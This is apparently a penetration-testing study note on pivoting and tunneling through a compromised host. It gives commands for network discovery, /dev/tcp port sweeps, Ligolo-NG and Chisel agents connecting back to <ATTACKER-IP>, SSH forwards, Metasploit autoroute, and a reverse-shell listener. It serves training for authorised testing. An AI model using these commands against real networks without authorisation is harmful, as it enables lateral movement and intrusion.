---
tags:
  - cpts
  - methodology
  - pivoting
  - tunneling
  - web-apps
  - owasp
date: "2026-08-16"
status: complete
difficulty: advanced
---
---
tags:
  - cpts
  - methodology
  - pivoting
  - tunneling
  - web-apps
  - owasp
date: "2026-08-16"
status: complete
difficulty: advanced
---

# 🌍 Phase 7 – Pivoting & Tunneling

> [!ABSTRACT] Goal
> Use a compromised host as a pivot point to access internal network segments not reachable from your attack machine.

> [!CAUTION] The Golden Rule
> **⚠️ Always map the internal network of a compromised host before pivoting.** Run `ip route`, `arp -a`, and `netstat -rn` to identify accessible subnets.

---

## 🗺️ 7.1 Network Discovery on Pivot Host

> [!EXAMPLE] Linux & Windows Network Enumeration
> ```bash
> # Linux – identify interfaces and routes
> ip addr
> ip route
> arp -a                         # ARP cache – nearby hosts
> cat /etc/hosts                 # Internal hostnames
> netstat -rn                    # Routing table
> ```
> ```powershell
> # Windows – identify interfaces and routes
> ipconfig /all
> route print
> arp -a
> type C:\Windows\System32\drivers\etc\hosts
> ```

> [!EXAMPLE] Native Bash Ping & Port Sweeps (No extra tools)
> ```bash
> # Ping sweep through pivot (bash one-liner)
> for i in $(seq 1 254); do ping -c 1 -W 1 192.168.2.$i > /dev/null && echo "Host 192.168.2.$i is up"; done
> 
> # Port scan through pivot (no nmap available)
> for port in 22 80 443 445 3389 8080; do
>   (echo >/dev/tcp/192.168.2.1/$port) 2>/dev/null && echo "$port open"
> done
> ```

---

## 🚇 7.2 Ligolo-NG (Recommended – Layer 3 VPN Tunnel)

> [!INFO] Concept
> Best choice for exams. Works like a VPN – no need for proxychains. Nmap and all tools work natively.

> [!EXAMPLE] Ligolo-NG Setup & Execution
> ```bash
> # ATTACKER SETUP
> # 1. Create TUN interface
> sudo ip tuntap add mode tun ligolo
> sudo ip link set ligolo up
> 
> # 2. Start proxy server
> ./proxy -selfcert -laddr 0.0.0.0:443
> ```
> ```powershell
> # PIVOT HOST (upload agent first)
> # Linux:
> # ./agent -connect <ATTACKER-IP>:443 -ignore-cert
> # Windows:
> .\agent.exe -connect <ATTACKER-IP>:443 -ignore-cert
> ```
> ```bash
> # ATTACKER – in proxy terminal (after agent connects)
> # ligolo-ng » session                    # Select the session
> # ligolo-ng » ifconfig                   # See pivot host interfaces
> # ligolo-ng » start                      # Start tunnel
> 
> # Add route to internal network
> sudo ip route add 172.16.5.0/24 dev ligolo
> 
> # Now you can reach 172.16.5.x directly from your machine!
> nmap -sC -sV 172.16.5.5              # Works without proxychains
> 
> # Add listener for reverse shells from internal hosts
> # ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
> # Internal hosts connect to pivot:4444 → forwarded to attacker:4444
> ```

---

## 🌉 7.3 Chisel (Layer 4 – HTTP Tunnel)

> [!EXAMPLE] Chisel Server & Client Setup
> ```bash
> # ATTACKER – start server
> chisel server -p 8080 --reverse
> 
> # PIVOT HOST – connect client
> # Option 1: Dynamic SOCKS5 proxy (use with proxychains)
> ./chisel client <ATTACKER-IP>:8080 R:socks
> 
> # Option 2: Forward specific port (internal service → local port)
> ./chisel client <ATTACKER-IP>:8080 R:3306:192.168.2.5:3306
> ```

> [!EXAMPLE] Using the Chisel SOCKS Proxy
> ```bash
> # Configure proxychains to use SOCKS5 (add to /etc/proxychains4.conf)
> # socks5 127.0.0.1 1080
> 
> # Use proxychains with any tool
> proxychains nmap -sT -Pn 192.168.2.5 -p 80,443,445
> proxychains evil-winrm -i 192.168.2.10 -u admin -p pass
> ```

---

## 🔑 7.4 SSH Tunneling

> [!EXAMPLE] SSH Port Forwarding Techniques
> ```bash
> # Local port forward – access internal service via attacker machine
> # Makes 192.168.2.5:3306 available on attacker:3306
> ssh -L 3306:192.168.2.5:3306 <user>@<pivot-IP>
> 
> # Dynamic SOCKS proxy through SSH (use with proxychains)
> ssh -D 1080 <user>@<pivot-IP>
> 
> # Remote port forward – pivot connects to attacker (useful when pivot can't be reached directly)
> ssh -R 4444:127.0.0.1:4444 <user>@<ATTACKER-IP>
> 
> # Double pivot (chain SSH tunnels)
> ssh -L 2222:<pivot2-IP>:22 <user>@<pivot1-IP>    # Forward pivot2 SSH to local:2222
> ssh -L 8080:192.168.3.5:80 -p 2222 <user>@127.0.0.1  # Through pivot2 to internal
> 
> # Maintain SSH session (prevent timeout)
> ssh -o ServerAliveInterval=60 <user>@<pivot-IP>
> ```

---

## 🎭 7.5 Metasploit Pivoting

> [!EXAMPLE] Meterpreter Autoroute & SOCKS Proxy
> ```bash
> # After getting a Meterpreter session on pivot host:
> # meterpreter> run post/multi/manage/autoroute SUBNET=192.168.2.0/24 NETMASK=255.255.255.0
> # meterpreter> run auxiliary/server/socks_proxy SRVPORT=1080 VERSION=5
> 
> # Or manually:
> # msf> use auxiliary/server/socks_proxy
> # msf> set SRVPORT 1080
> # msf> set VERSION 5
> # msf> run -j
> 
> # msf> route add 192.168.2.0/24 <session-id>
> 
> # Use proxychains with any tool (update proxychains.conf)
> proxychains nmap -sT -Pn 192.168.2.5
> ```

---

## 🔄 7.6 Internal Network Re-Enumeration (After Pivot)

> [!CHECK] Post-Pivot Checklist
> After establishing pivot access, repeat ALL enumeration steps against internal hosts:
> - [ ] Host discovery on new subnet
> - [ ] Full port scan on all discovered hosts
> - [ ] Service enumeration per host
> - [ ] Check for AD / DC (port 88, 389, 445 on same host)
> - [ ] Check for internal web apps (8080, 8443, 8888)
> - [ ] Look for shared storage (NFS, SMB)
> - [ ] Check for management interfaces (IPMI, iDRAC – port 623, 443)
> - [ ] Check SNMP across the subnet

---
---

